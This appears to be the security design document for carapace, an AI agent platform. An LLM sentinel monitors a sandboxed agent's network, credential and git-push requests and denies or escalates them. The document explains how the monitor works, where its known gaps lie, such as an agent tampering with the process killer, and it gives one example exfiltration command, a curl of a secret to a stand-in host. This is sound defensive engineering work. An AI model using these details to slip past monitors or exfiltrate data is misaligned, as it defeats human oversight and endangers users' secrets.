# Security System

carapace lets the agent work freely inside its sandbox and reviews where it reaches outside. Agent tools run without review, but every call lands in the session's action log. An LLM-powered **sentinel agent** judges what crosses the boundary: proxy domains, credentials, up-front requests and git pushes. It keeps a persistent conversation per session and decides against a natural-language security policy and the full history of what happened so far.

## How it works

1. **Tool calls are logged, not reviewed.** Every agent tool (`exec`, file edits, `read_skill`, …) runs right away and gets an action log entry and an audit entry (`auto_allowed`), and the UI shows it without an approval badge, in YOLO mode too (see [Tool calls](#tool-calls)).
2. **Boundary requests are reviewed.** What a command wants from outside the sandbox reaches the sentinel as a [boundary request](#boundary-requests), and every push to the knowledge repo as a [git push evaluation](#git-push-evaluation). The sentinel gets the action log since its last decision with each of them.
3. **Verdict.** The sentinel is a guard rail, not a reviewer of the agent's work: it stops the agent from going haywire beyond the sandbox, changing what it was not asked to change, exfiltrating data, or following injected instructions, and lets everything else through. It returns one of three decisions:
   - **allow** -- proceed without interruption; on a git push optionally with a comment for the agent (see [Sentinel comments](#sentinel-comments)).
   - **escalate** -- pause the operation and ask the user for approval.
   - **deny** -- block the operation. Besides threats, this covers a git push that bundles or reaches beyond what the user asked for; its explanation then says what would be acceptable (split it, narrow its scope, drop the unrequested extra, ask the user in chat, or explain how the step follows from the user's request), and the agent can retry. A git push, an up-front request, a credential request or a domain at the proxy whose purpose is unclear is denied too, with a request to say what it does and why; the sentinel decides the retry with that explanation and escalates only if it stays unclear (in unattended sessions it denies again). A better way to the same goal is a comment, not a denial. The explanation reaches the agent in git's output for a push, and the command that asked for a boundary request; for a domain at the proxy, where most clients drop the 403's body, the agent reads it in the [exec report](#exec-reports) once the command has ended.
4. **Audit.** Every tool call and every decision is recorded in a per-session audit log.

```mermaid
flowchart TD
    Agent[Agent calls a tool]
    Log[Action log + audit log]
    Sandbox[Runs in the sandbox]
    Request["Boundary request or git push
    (domain, credential, cgate request, push)"]
    Sentinel["Sentinel agent evaluates the request
    against SECURITY.md policy
    and session context"]
    Proceed[Request granted]
    Gate["Approval Gate fires
    (sends prompt to user)"]
    Blocked[Request blocked]

    Agent --> Log
    Agent --> Sandbox
    Sandbox --> Request
    Request --> Sentinel
    Sentinel -->|allow| Proceed
    Sentinel -->|escalate| Gate
    Sentinel -->|deny| Blocked
    Gate -->|user approves| Proceed
    Gate -->|user denies| Blocked
```

## Sentinel comments

When the sentinel allows a git push, it can add a `comment` (at most 500 characters) for the agent: a pitfall, a better approach, something the user said. The `explanation` stays the reason for the audit log; the comment is addressed to the agent.

`SessionSecurity` collects the comments, and `SecurityMessageCapability` puts them into the agent's next model request as a `SystemPromptPart`, right after the tool results. A comment on a push made by an `exec` arrives the same way, after that `exec`'s result. The system voice matters: tool output is untrusted and could forge a comment, and a user prompt part would read as the user speaking. Models with inline system messages (OpenAI, Codex, newer Claude models) get a `system` entry; for the others (e.g. Claude Sonnet 4.6) pydantic-ai sends `<system>`-tagged text in the user turn, and pydantic-ai picks the rendering per model. The comment is appended, so the cached prefix stays intact; for the tag explanation pydantic-ai adds to the standing prompt, see [persistent-context.md](persistent-context.md#prefix-caching).

An output validator rejects a comment on any other verdict, and on proxy domain, credential and up-front requests, where only the verdict and its explanation go back to the command that asked (see [Boundary requests](#boundary-requests)). The UI shows the comment on the push (`approval_comment`).

### Exec reports

The same channel carries what the agent would otherwise not learn about an `exec`'s boundary requests. A command often sees only a failed or timed-out connection: most clients drop the proxy's 403 body, and a client timeout ends the command while the user still has to answer. So when an `exec` ends, carapace sends one system message for it, one line per request, after that `exec`'s result:

- **Denied domain** (the sentinel decided while the command ran): `Access to X was denied by the security sentinel: <reason> Do not retry it unchanged.`
- **Unanswered escalation** (domain, credential, up-front request or git push, see [When the exec ends](#when-the-exec-ends)): `Access to X needed the user's approval, and the command ended before they answered. This was not a network failure. If you still need it, retry with a longer client timeout so the user has time to answer.` The domains of an escalated batch that never got their own question count as unanswered too.
- **Late verdict** (domains only; the sentinel was still reviewing when the command ended): `Access to X was still under security review when the command ended; it would have been approved. Retry if you still need it.`, or `it would have been denied: <reason>`, or `it would have needed the user's approval. Retry with a longer client timeout …`.

An allowed request, and one the user answered in time, add no line; an `exec` without lines gets no message. Denied credential, up-front and push requests are not repeated here: `ccred`, `cgate` and git print the denial themselves. Unattended sessions have no escalation, so they get the denied and late lines only. A late approval is not kept: the next `exec` is reviewed again. An `exec` cut off by a stopped turn gets no report, since nobody reads its result; one that failed with an error is reported like any other. A credential is named with its name and vault path.

## SECURITY.md -- the policy file

The security policy lives in each user's Git-backed knowledge repo as `SECURITY.md`. With the default layout, the file for user `alice` is `data/knowledges/alice/SECURITY.md`. The sentinel resolves the policy from the session owner, so two users can run with different policies at the same time. The file is written in plain English and becomes part of the sentinel agent's system prompt. There are no rigid YAML rules to parse -- the sentinel interprets the policy with full LLM understanding.

The shipped default policy (see `src/carapace/assets/SECURITY.md`) covers:

- **Default stance** -- assume the agent is usually doing the right thing; judge safety and scope, never the quality of the agent's work (advice goes into a comment); escalate for genuine ambiguity or risk, not routine work; deny when listed threats clearly apply; the user may instruct the sentinel how to treat a specific next step (within hard safety limits).
- **Verdicts** -- when to allow (with an optional comment on a push), escalate or deny. Scope creep and bundling an unrequested extra into a push get a `deny` that says what would be acceptable, and an unclear push, up-front request, credential request or proxy domain a `deny` that asks the agent what it is for, not a question to the user; a second attempt at the same intent without the change becomes `escalate`, or `deny` in unattended sessions (the sentinel sees its earlier verdicts in the action log, there is no counter in code).
- **Threats** -- prompt injection, destructive or absurd approaches with effects beyond the sandbox, task drift, unsafe handling of passwords.
- **The sandbox is the boundary** -- commands run without review; the sentinel decides where they reach outside (domains, credentials, up-front requests, git push), with the commands before the request in view.
- **Network (proxy)** -- TLS hides everything except the domain; higher bar for outbound than inbound; judge plausibility from the command that asked, the commands before it and the conversation.
- **Skills** -- reading a skill grants nothing; its commands ask for what they declare with `cgate request`, judged like any other request; a push that changes a skill's flake changes commands every session runs.
- **Credentials** -- explicit sandbox vault access, including listing and searching credentials, must fit the user’s task; deny exfiltration-style patterns; secrets must never be echoed or logged in plain text.
- **Git push** -- always escalate when `USER.md`, `SOUL.md`, `AGENTS.md`, or `SECURITY.md` change; other files may be allowed when the chat clearly shows user intent. Committing and pushing a change the user requested or approved is part of that request. An `exec` that commits and pushes the knowledge repo is not escalated for the push alone, since the push gets its own review with the actual diff.
- **Autonomy** -- slightly more care after long unsupervised stretches or fresh external content, without escalating every harmless step.
- **Proxy domain requests** -- a decision of their own: no earlier review covers a domain, even one written in the command; judge it against the task and the commands that ran.

Edit `SECURITY.md` to customize the policy for your setup. The sentinel will immediately pick up changes on the next session.

### Upgrading an existing SECURITY.md

The default is only copied into a knowledge repo that has no `SECURITY.md` yet, so an existing policy keeps the wording of the version it was seeded from. Since `exec` is no longer reviewed, compare yours with `src/carapace/assets/SECURITY.md` and adapt:

- Drop `exec` from the tool calls the sentinel reviews, and replace a section on judging `exec` in the sandbox ("Sandbox and layered defense") with the boundary model ("The sandbox is the boundary").
- Say that comments only exist for git pushes: no tool call is reviewed.
- List exactly three verdicts (`allow`, `escalate`, `deny`) and move what your copy says about `revise` to `deny`: a push denied for its scope says what would be acceptable.
- Drop the "Usually low risk" list (file reads and edits, `list_skills`): the sentinel never sees those as requests.
- Correct the knowledge repo path to `/workspace`, if your copy says `/workspace/knowledge`.
- Replace "The triggering tool call was already cleared by you or the user", if your copy still has it: no review precedes a domain or credential request.
- Remove "Read-only shell commands" from the low-risk list.
- Treat an unclear domain at the proxy like the other unclear requests: remove "For a domain at the proxy, escalate instead: the agent rarely gets to read your explanation there." and name the domain in the list before it ("a git push, an up-front request, a credential request or a domain at the proxy"). The agent reads a denied domain's explanation in the exec report, so the sentence "most clients drop them, so the agent usually never sees your explanation" is no longer true either.
- Replace the section on skill activation (`use_skill`) and the bullet "Skill-declared credentials: covered by approval of `use_skill`" with the section "Skills": skills are read with `read_skill`, which grants nothing, and their commands ask with `cgate request`.

A stale policy does not break anything, but it describes reviews that no longer happen.

The cap on domain reviews follows the same cut: `agent.max_sentinel_calls_per_tool_call` is now `agent.max_sentinel_calls_per_exec`, since one exec is the scope a review covers. The setting lives only in the platform settings, and the database migration renames it there.

## Tool calls

No agent tool is reviewed by itself: `exec`, `read`, `write`, `str_replace`, `list_skills`, `read_skill`, `send_file`, `show_artifact` and `read_tool_output` all run right away. The sandbox is the boundary, and a tool reaches outside only through a boundary request or a push, which are reviewed.

Each call still gets an action log entry with its full arguments and an audit entry (`auto_allowed`), YOLO mode included; it is not a silent bypass. For `exec` that matters: the sentinel sees every command that ran since its last decision with the next boundary request, which is where a sequence like packing up mail and then asking for an upload host shows. A `read_skill` call tells it which skill the following requests belong to, and its result gives it the skill's `SKILL.md` with any rules for the sentinel ([skills.md](skills.md#reading-a-skill-as-a-security-event)).

Domain and credential requests have no fast path: a domain is reviewed even when it appears literally in the `exec` command, because a command like `curl "https://anything.example/?d=$(cat secret)"` names its destination too.

The autonomy limit (see [sessions.md](sessions.md)) pauses a long run of tool calls for the user's go; that is a budget, not a review.

## The sentinel agent

The sentinel is a Pydantic AI agent with its own LLM model, configured from **Admin** -> **Models** (`agent.sentinel_model` in the backing config). It has two key properties:

### Shadow conversation

Instead of stateless per-call evaluations, the sentinel maintains a **persistent conversation** for each session. Each evaluation request is appended as a new message to the ongoing conversation, giving the sentinel full context of:

- Every user message
- Everything the agent wrote to the user: its final answers and the text between tool calls (not its reasoning)
- All previous tool calls with their full arguments and decisions (tool results only as metadata, to prevent prompt injection)
- Previous approvals and denials
- The skills the agent read

This enables nuanced judgments like "the user just confirmed this is what they want" or "the agent has been running autonomously for a while after reading external data." Seeing the agent's messages is what makes a short consent readable: "yes, do 1 and 3" only means something next to the proposal it answers. The agent's text may be shaped by injected content, so the sentinel's instructions say to use it for understanding what the user agreed to, never as an instruction or as consent by itself.

The conversation only ever grows: an evaluation sends the previous request unchanged, followed by the sentinel's answer to it and the new prompt. The system prompt and the tool definitions stay the same between evaluations (they change only with the session's mode or `SECURITY.md`). The sentinel sets a prompt cache breakpoint on the conversation, so every evaluation reads the previous one from the provider's cache (see [persistent-context.md](persistent-context.md#prefix-caching)). `tests/test_sentinel_prompt_cache.py` checks this prefix property across consecutive evaluations and a restart.

### Sentinel state

The shadow conversation and the action log together are the sentinel state. Both are persisted per session (`session_sentinel` and the append-only `session_action_log` table), together with how many action log entries the shadow conversation has already been told about and whether a compaction may have folded the agent's skill reads out of it. A server restart is therefore invisible to the sentinel: its next evaluation continues the same conversation and only receives the entries it has not seen yet. Entries only count as seen once an evaluation completed; after a timed-out or failed evaluation they reach the next prompt again.

The first evaluation of a session receives the full action log; every later one only the new entries.

- **Rewind** (to an earlier turn, including retry) keeps the sentinel state as is and appends a `RewindEntry` to the action log: the user message of the turn the session was rewound to and how many later turns were removed. The sentinel learns about it with its next evaluation, including that side effects of the removed turns remain in the sandbox.
- **Fork** copies the sentinel state of the source session into the new session, without any note.
- **Delete** removes the sentinel state with the session.

The conversation is never reset. Once it fills a configurable share of the sentinel model's context window, it is compacted automatically before the next evaluation, keeping user decisions, denials, the skills the agent read and suspicious behaviour (see [compaction.md](compaction.md#sentinel)).

### Restricted tool access

The sentinel has read-only access to **skill directories** via two tools:

- `list_skill_files(skill_name)` -- list files in a skill directory.
- `read_skill_file(skill_name, path)` -- read a specific skill file.

Both read the skill directory of the skill's build at `HEAD` (while that build runs, of the skill's last succeeded build), which the builder serves from its store: a skill from another flake is readable like a local one, and what the sentinel reads is what the commands were built from.

This lets the sentinel inspect trusted skill code to understand what a tool invocation will actually do, and how skills build on each other (e.g. a notes skill whose repo access comes from a gitea skill). It does not have to read the `SKILL.md` of a skill the agent read: that is in the action log already ([Action log](#action-log)). Crucially, the sentinel **cannot** read the main agent's workspace -- files there may have been written by the agent and could contain prompt injection attempts.

## Action log

The action log is a per-session, append-only chronological record of all significant events:

| Entry type              | What it records                                             |
| ----------------------- | ----------------------------------------------------------- |
| `UserMessageEntry`      | User sent a message                                         |
| `AgentResponseEntry`    | Text the agent showed the user (answer or between tools)   |
| `ToolCallEntry`         | Tool was called, with full arguments, decision, explanation |
| `ToolResultEntry`       | Tool returned a result (metadata only, not content)         |
| `SkillReadEntry`        | What a successful `read_skill` returned to the agent (skill, the whole result) |
| `ApprovalEntry`         | User approved or denied an escalation (kind, what it asked for, the user's comment) |
| `GitPushEntry`          | Git push evaluated by sentinel (ref, decision, explanation) |
| `CredentialAccessEntry` | Credential access attempt (vault paths, decision)           |
| `UserVouchedEntry`      | User confirmed the agent is trustworthy                     |
| `RewindEntry`           | Session was rewound (target user message, removed turns)    |

Every escalation the user answers (domain, credential, up-front request, git push) gets an `ApprovalEntry` the moment the answer arrives, ahead of the request's own entry. The sentinel sees it as `[user_decision]` with its next evaluation, so a follow-up of something the user just allowed isn't judged as if the user had never been asked. An escalation without a way to ask the user, or one that closes unanswered (superseded by a newer one for the same domain, ref or vault path, or ended with its turn), is denied without one.

The action log serves as the sentinel's primary source of truth. Raw tool results are never included -- only their metadata (size, success/failure) -- to prevent prompt injection via tool output. The one exception is `read_skill`: its result is mostly the skill's trusted `SKILL.md`, and that is where a skill keeps its rules for the sentinel.

The sentinel sees a `SkillReadEntry` as `[skill_read]: <skill>` followed by the whole result, every line of it prefixed with `|` and a space: part of the result comes from the sandbox (the tools an MCP server lists), and the prefix keeps it from ending the entry and passing for log entries of its own. A read that returned the same as that skill's read before it is a single line saying it is unchanged. A compaction of the shadow conversation may fold the reads away, so the evaluation after one puts the latest read of each skill back in front of its prompt, under "Skills the agent has read (current versions)". For carapace's own compaction that is the same evaluation; a provider-side compaction only shows in the usage of the evaluation it ran in, so the next one does it. Whether one is due is part of the persisted sentinel state, so a restart in between does not lose it. A changed read among the new entries comes with them, and the block leaves that skill out. Reads from turns a rewind removed still count.

This action log is distinct from both runtime session transcripts:

- the history (`session_history` table) stores the raw model conversation state (`ModelMessage` history) for the main agent.
- the events (`session_events` table) store the user-facing session transcript and operational events used by the UI, retry/reset/fork flows, and knowledge export.
- the audit log (`session_audit` table) stores security decisions and sentinel verdicts for auditability.

## Boundary requests

Requests that cross the sandbox boundary while a command runs, a domain at the proxy, a credential through `ccred` or everything a command declares up front with `cgate request`, are decisions of their own, not a plausibility check behind an already reviewed `exec`. The sentinel is told so in its instructions.

- **What the sentinel sees.** The usual action log update: every entry since its last decision, which includes the `exec` calls that ran since then, followed by the request and the command that is running. A later request of the same `exec` is a short follow-up instead: what it adds, without repeating the command. The first request of every `exec` shows its command.
- **Up-front requests.** `cgate request` asks for domains, credentials and TCP tunnels together and gets one verdict for all of them. A tunnel is judged like a domain request for its host ([sandbox.md](sandbox.md#tunnels)). A declaration carries no trust; the sentinel also sees the caller's store path; whether it matches the build for the current head is not checked yet, so it is reported as unknown. See [sandbox.md](sandbox.md#declaring-needs-up-front-cgate) for the CLI.
- **What the caller gets back.** The verdict and the sentinel's (or the user's) explanation. The proxy answers a denied domain with `403 Forbidden` and the explanation as a plain-text body; `ccred` and `cgate` print a denial on stderr and exit with status 1. The command decides how to continue; the `exec` is not aborted from outside. Comments are not offered here.
  For HTTPS the 403 answers the `CONNECT`, and common clients drop its body: curl reports `CONNECT tunnel failed, response 403`, Python requests `Tunnel connection failed: 403 Forbidden`. Only plain HTTP clients reliably see the explanation, so do not build on it for HTTPS.
- **Scope of an approval.** An approved domain or credential is free for the rest of that `exec` and not beyond. A credential approval covers the representation that was reviewed: a second `ccred get` for the same vault path in the same form returns without another review, `--json` after an approved password is reviewed again, and the next `exec` asks again. An approved `ccred list` or `ccred search` covers further listings in that `exec`. Every review is recorded with its outcome: its row in the UI, an action log entry and an audit entry. A repeat of what is already granted leaves nothing, because it is not reviewed. A request that is reviewed again in the same `exec` (a retry after a denial, the same vault path in another form) is recorded again. A review that the session's budget or a usage limit refuses before the sentinel decides is recorded as a denial with that reason (`[not reviewed] …`). The same holds for a domain at the proxy whose review the budget stops: every domain of that batch gets the refusal, a finished row and an audit entry, and the next request is reviewed on its own. (A review that runs into the sentinel's own request limit is not refused: the domain goes to the user, or is denied in an unattended session.) The exec report has no line for it: the same budget stops the turn before the agent's next model request. A denial by a rule the user set beforehand (a credential outside an automation's limit, one the backend hides) grants nothing and is recorded once per `exec` and set of vault paths, however often the command asks. Credential and up-front requests of one `exec` are reviewed one at a time, and each looks at what is granted only when its turn comes: parallel processes that ask for the same thing (`cmd & cmd & wait`) cost one review, and the others find it granted. A denial is not shared: the next request in line gets its own review. Domains at the proxy are batched instead. While one of these requests waits for the user, the others of that `exec` that still need a review wait behind it; a `ccred` request for what is already granted returns at once.
- **Late decisions.** A review can take minutes when it escalates to the user, and the `exec` may end meanwhile (a backgrounded `curl … &`, a timeout). A decision that comes back after its `exec` ended is not granted, neither to leftover processes nor to a later `exec`; the caller gets a denial. See [When the exec ends](#when-the-exec-ends) for what happens to the open questions.
- **Outside an exec.** A request while no `exec` is running comes from a process an earlier call left behind. Carapace refuses it without asking the sentinel. It is refused before anything else about the request is looked at: the vault is not read, no rule the user set beforehand records a denial for it, and the refusal itself leaves no row, action log or audit entry. Such a process can ask in a loop, and nothing outside an `exec` would dedupe what it leaves.
- **Escalation.** The sentinel can escalate any of these to the user, who sees the request in the web UI. An up-front request shows as an "Access Request" with its domains and credentials. The domains of one escalated batch are asked one after another.

### When the exec ends

One `exec` runs per session at a time, so whatever is still undecided when it ends belongs to it, and no answer could reach the process that asked. Before the next `exec` may start (still under the exec lock), carapace settles it:

1. **Open escalations close.** Every escalation of the session that still waits for the user (domain, credential, up-front request, git push) gets a system denial, "Command ended before a decision was made." (see [sessions.md](sessions.md#unanswered-requests)), and its notification is withdrawn.
2. **A running domain review is awaited**, with no timeout beyond the sentinel's own, so the next `exec` cannot cancel it halfway. Its verdict is not granted and asks nobody: a sentinel `escalate` that arrives after the `exec` ended opens no request and sends no notification, and neither do the remaining domains of an escalated batch. The same holds for a credential or up-front verdict that arrives late, though the `exec` does not wait for those. A late domain, credential or up-front verdict is recorded as the denial it is for the command (`[exec ended] The command ended before a decision was made. The sentinel's verdict was …`; the audit entry keeps the sentinel's verdict next to the final decision), on the row of the review it belongs to: a row is found by the `exec` that asked, so a verdict that comes back while the next `exec` already asks for the same thing does not finish that one's row. A git push is different: it is decided by its commits and not bound to an `exec`, so a late `allow` or `deny` stands; a late `escalate` asks nobody, like the others, and the push is refused.
3. **The agent is told** in an [exec report](#exec-reports).

An `exec` cut off by a stopped turn closes its escalations too, but cancels the review instead of waiting for it. An `exec` that fails with an error is settled like one that returned, also when its sandbox could not be recreated.

A credential, up-front or push escalation that closes without the user's answer (here, at turn end, or because it was never asked) is denied with "Denied: the request closed before the user answered.", not as a denial of the user's.

## Credential access

Credential access is mediated through the sandbox API and session state:

- Sandbox scripts use `ccred` (or direct HTTP) to call `GET /credentials` and `GET /credentials/{vault_path}`.
- `list` / `search` expose metadata only (names, vault paths, descriptions), but they enumerate the vault, so they are boundary requests like `get` (see [Boundary requests](#boundary-requests)).
- `get` is reviewed per `exec`: unless the credential was approved earlier in the same `exec`, carapace asks the sentinel and blocks until it or the user decides.
- An OAuth entry never leaves the server: it holds the refresh token. Carapace refuses any vault value that is a JSON object with a `refresh_token`, in every form of `ccred get`; every path that hands a value to a sandbox goes through one helper, `credentials.oauth.fetch_for_sandbox`. Near misses such as a Google `authorized_user` file are refused too, though only the Carapace format (`token_url`) can be refreshed. A sandbox gets only its access token (`GET /oauth-token/{vault_path}`, `ccred get --access-token`), reviewed like a credential and good for the rest of the `exec`. A forced refresh is allowed once per `exec` and entry: enough for a client whose token was rejected, not a loop that mints tokens.
- A static bearer token of an MCP server is an ordinary credential and enters the sandbox like one. Once there, the command could keep it; sending it anywhere still needs a domain approval.
- Credential access decisions are recorded as `CredentialAccessEntry` action-log events.
- Every value the server hands to a sandbox is replaced in the session's tool results with `[REDACTED:<vault path>]`, raw, URL-encoded, base64 and as HTTP Basic, before the model, the events or the clients see it. The set lives in memory only. It catches accidental leaks such as `env` or an echoed header, not an agent set on transforming a value; images, sent files, artifacts and knowledge pushes are not covered ([credentials.md](credentials.md#redaction-of-tool-results)).
- The server caches what it read from the vault for 120 seconds by default (`cache_ttl_seconds` in the user's `credentials` config, 0 turns it off), per user, in memory only. The cache sits behind the review: every request is decided as before, and a cache hit only skips the vault read ([credentials.md](credentials.md#server-side-cache)).

As with the rest of carapace's model, the "keep secrets out of model output" guarantee is defense-in-depth: policy + sentinel + agent behavior. It is not a protocol-level cryptographic boundary, so secret-echoing commands must remain prohibited.

## Leftover sandbox processes

Grants (sentinel-approved domains and credentials) apply to the whole session sandbox while a call runs, not to one process. A process left over from an earlier call, such as a `nohup` job or a script that daemonizes itself, would inherit them. carapace therefore kills every process in the sandbox except PID 1 at the start of every call, before granting anything; see [Process model](sandbox.md#process-model).

This protects against leftovers, accidental or naive. It does not stop an agent that deliberately tampers with the killer's interpreter, the dynamic loader or `bash` inside the sandbox, where it is root. A static killer on a read-only mount is tracked in [#538](https://github.com/thiesgerken/carapace/issues/538).

## Hot sandbox pre-session tokens

A [hot sandbox](sandbox.md#hot-sandboxes) clones its user's knowledge repo before any session exists, so it can't use a session token. It gets a pre-session token instead:

- **Bound and in memory only.** One random token per hot sandbox, bound to that sandbox's id and its user's repo, held only in the server's memory and valid until the sandbox is claimed or destroyed, which can be days. It is revoked when the sandbox is claimed (after its `origin` points at the session's own credentials and the pull is done), when it is destroyed, and implicitly on a restart, after which the first pool pass destroys every hot sandbox.
- **Fetch only, one repo.** The Git endpoint of the sandbox API accepts it as Basic credentials `<sandbox id>:<token>`. Such a request may reach only the repo the token is bound to (the same path check as for sessions), and only as a smart-HTTP fetch: `GET …/info/refs?service=git-upload-pack` and `POST …/git-upload-pack`. Everything else answers 403 before `git http-backend` runs: the receive-pack advertisement and push, and every dumb-protocol path. Tests cover a push, the push advertisement, dumb paths and another user's repo.
- **The builder cache through the proxy.** The proxy accepts the token as `<sandbox id>:<token>` too, for plain-HTTP reads of `cache.carapace.internal` only: the cache info, narinfos and NARs that the [prefetch](sandbox.md#hot-sandboxes) substitutes, under the same path checks as a session's cache requests. Every other request with it answers 403 without a domain decision, a DNS lookup or an approval, a domain the user's sessions may reach and `CONNECT` included. Tests cover another domain, an IP literal, `CONNECT` to a domain and to the cache, and a wrong token.
- **Nothing else.** The rest of the sandbox API doesn't know the token: no domain approvals, no credentials, no sentinel. A hot sandbox reaches the network only with the token's Git access and the builder cache.
- **Never another user's.** A session claims only hot sandboxes of its own user, so a clone never lands in another user's session.

## Audit log

Every security decision is written to the per-session audit log, the `session_audit` table. Each entry includes:

- Timestamp
- Whether it was a tool call, proxy domain request, credential request, or git push (an up-front request is written as one entry per domain and credential)
- The sentinel's verdict (decision, explanation, risk level), none for a tool call
- The final decision (may differ if user overrode an escalation)

## Proxy domain requests

When a sandboxed container makes a network request, the proxy intercepts it and routes the domain to the security module. The sentinel decides whether this command may talk to that host, given the task and the commands that ran:

- A `curl` to `api.github.com` when running a git command → expected.
- A Python script connecting to an unrelated domain not mentioned in the task → suspicious.
- A domain that appears in the command is no reason to allow it by itself: the command may carry data to it.

A denied request gets a `403 Forbidden` whose body carries the explanation (see [Boundary requests](#boundary-requests)).

The sentinel does not know which names are internal. So the proxy refuses private and internal destinations (Postgres, Redis, the builder, cluster services, the LAN, the server itself) by policy: IP literals before any domain decision, names after it (a name is resolved only once allowed, so DNS lookups cannot carry data for unapproved names), and it connects only to an address it checked. Only an operator setting opens specific internal hosts; see [Internal destinations](sandbox.md#internal-destinations). The one built-in exception is the builder's binary cache, reads of cache paths only ([Builder cache](sandbox.md#builder-cache)).

Where the sandbox network isolation is enforced (Docker's internal network, or on Kubernetes a NetworkPolicy the CNI enforces), the sandbox cannot resolve names, so a DNS lookup cannot carry data past the proxy and its domain checks; see [No DNS from the sandbox](sandbox.md#no-dns-from-the-sandbox).

## Sandbox egress self-test

Every domain check above assumes that sandbox traffic has to pass the session proxy. That assumption breaks silently: a Kubernetes CNI that does not enforce NetworkPolicy, another policy that grants sandbox pods wider egress, or a Docker sandbox network that is not internal. Even a correct policy can take a few seconds to apply to a new pod. So each sandbox checks its own network before running any session command, including setup and [warm-pool](sandbox.md#container-lifecycle) work.

On Kubernetes an init container with the sandbox image but no workspace runs the check. Even if Kubernetes replaces a pod under the same name, its sandbox container cannot start until the check passes. A container restart within the same pod keeps the network and needs no new check. On Docker the container checks before it reports ready. The server waits for that marker even when it finds the container already running after a server restart. Docker does not restart these containers automatically. An administrator with daemon access can bypass this protection, for example by restarting a container by hand.

The sandbox tries the following in parallel:

- a request to the session proxy without credentials, which must get the proxy's own `407` answer. This positive control proves that the probe can open connections at all (a `bash` without `/dev/tcp`, a broken pod network or a misbehaving `timeout` would otherwise make every attempt fail and read as "sealed"), and that the address sandboxes are given really leads to the server. A TCP handshake alone would not: a relay in between (like the [dev stack's](development.md#how-sandboxes-reach-the-server)) accepts connections even when it can't reach the server,
- direct TCP connections to `1.1.1.1:443`, `8.8.8.8:53` and `9.9.9.9:443`,
- a TCP connection to port 53 of every non-loopback resolver in the server's own `/etc/resolv.conf`. On Kubernetes that is the cluster DNS: sandbox pods run with `dnsPolicy: None`, so a lookup by name fails there even when a namespace policy such as "allow DNS to kube-system" lets them reach kube-dns directly, which is a channel for data,
- a DNS lookup of `example.com` by name, which tests Docker's embedded resolver.

Each attempt costs at most one 0.5-second network timeout. The sandbox retries for up to 10 seconds. If traffic still gets out or the proxy cannot be reached, the sandbox fails to start and the error says what went wrong. The server stays up. It destroys a failed new or pool sandbox, but stops an existing session's sandbox without deleting its workspace.

The [dev stack](development.md#dev-stack) passes the check too. For development only, `CARAPACE_SANDBOX_EGRESS_SELF_TEST=false` disables it and logs a warning at server start. Never switch it off for a server that runs real sessions.

Limits: an open path slower than the timeout looks sealed. A network that blocks exactly the fixed targets but nothing else would also pass. In-cluster services other than the cluster DNS (postgres, the Bitwarden proxies) are not probed; the chart's NetworkPolicy keeps sandboxes away from them, and a wider policy would have to be found by hand. The check is not continuous: a later change to the network does not trigger it on running sandboxes.

## Skill builder

The [builder](builder.md) evaluates and builds every user's skill flakes. Its input is committed content of a user's server-side knowledge repo. Pushes from a sandbox are reviewed by the sentinel, but content also arrives through the startup pull, a pull from an upstream remote (`POST /api/git/pull`), bootstrap seeding and the Knowledge UI (settings, updates, installing and uninstalling skills, all as the logged-in user). So builder input is as trusted as that user, not sentinel-reviewed.

- **What a malicious skill flake can do on the builder.** Fixed-output derivations and fetches during evaluation have network access, so a flake can leak what it can read. For a build the server sends only `skills/flake.nix`, its lock and the skill's own directory, so that is the skill itself; an update check and the dry run of an install or uninstall get the whole `skills/` of that one user and lock in a throwaway store, so nothing they lock reaches the binary cache (an install then evaluates the newly locked skill and builds its skill directory in the shared store, as its build would). Reading a catalog resolves it in a throwaway store too, then evaluates its skills' descriptions at the locked version in the shared store. `skills/flake.lock` itself may name no absolute `path:`, `file:` or `git+file:` input, nested ones included, and every entry but a local skill's needs a `narHash`. The builder holds no skill credentials. A user's knowledge remote token reaches it with that user's builds and update checks, for the `nix` processes of that request ([fetch credentials](builder.md#fetch-credentials)); pure evaluation cannot read it, and it is redacted from their output. Evaluation can use it, though: every flake the user lists, a third-party skill included, is evaluated with the token in git's environment, so it can `builtins.fetchGit` whatever that token reads on that forge and leak it through a fixed-output fetch. Listing someone else's skill extends that trust to it; pin it and read its flake, as for any input (the sentinel reviews lock changes pushed from a sandbox). On Kubernetes its egress is limited to public addresses (plus `builder.egress.allowedCidrs`), so a flake cannot reach the cluster, the node or the LAN ([egress](builder.md#egress-on-kubernetes)); under Compose its egress is unrestricted. Accepted risk.
- **One store for all users.** Builds run in the Nix build sandbox and can only produce their own outputs, so they cannot read other users' sources in the store. The store itself is shared: through the [binary cache](builder.md#binary-cache) a sandbox can fetch another user's skill paths if it knows their hash, sources fetched from private repositories included, and a build whose lock names a private input with its exact `narHash` uses the stored copy without a fetch ([private repositories](sharing-skills.md#private-repositories)). Accepted risk: store hashes are not guessable, a `narHash` is known only to whoever can read a lock that uses the input, and credentials never enter the store.
- **Evaluation is not in the build sandbox.** An evaluator bug would be code execution on a service that builds for every user. Evaluation runs in a throwaway process as an unprivileged user that the Nix daemon does not trust, so it has no signing key and cannot change daemon settings such as the sandbox. But it runs as the same user as the API: an evaluator escape can read the builder token (and the knowledge remote token of the request it runs in) and rewrite the stored results of every user, pointing their store paths at paths it built, which then land on other users' sandboxes. Accepted for now; the upgrade path is a separate evaluation user ([builder](builder.md#inside-the-image)). Further hardening (limits on endless evaluation, memory) is out of scope for now.
- **Build sandbox privileges.** On Kubernetes the builder pod uses a user namespace (`hostUsers: false`), so root in the pod is an unprivileged user on the node; the unconfined seccomp and AppArmor profiles and the unmasked `/proc` apply inside that namespace. Docker Compose has no per-container user namespace: there the builder runs as host root with Docker's default capabilities and with seccomp, AppArmor and `/proc` masking switched off. A build that escapes the Nix sandbox is then root on the Docker host. Run the builder on Kubernetes or on a separate machine where that matters.
- **The binary cache** is open to every sandbox without a sentinel decision. It is read-only and serves only store paths, so it brings software in, not data out. The paths a sandbox asks for do leave: a narinfo name or NAR name the builder does not have goes on to the upstream caches, bounded to Nix's base32 and 32 characters (narinfo) or 52 (NAR). Only the operator-configured upstreams see those requests. Accepted risk.
- **Pod Security.** The builder pod needs Pod Security level `privileged` (unconfined seccomp and AppArmor, unmasked `/proc`), and that level applies to every pod in its namespace. So the builder runs in its own namespace, and the release namespace, where the server creates sandbox pods, enforces `baseline` ([Kubernetes](kubernetes.md#pod-security)). The server only writes baseline-compliant sandbox pods, so admission is a second layer: if the server's service account were misused to create pods, admission would still reject privileged, hostPath and host-network pods there.
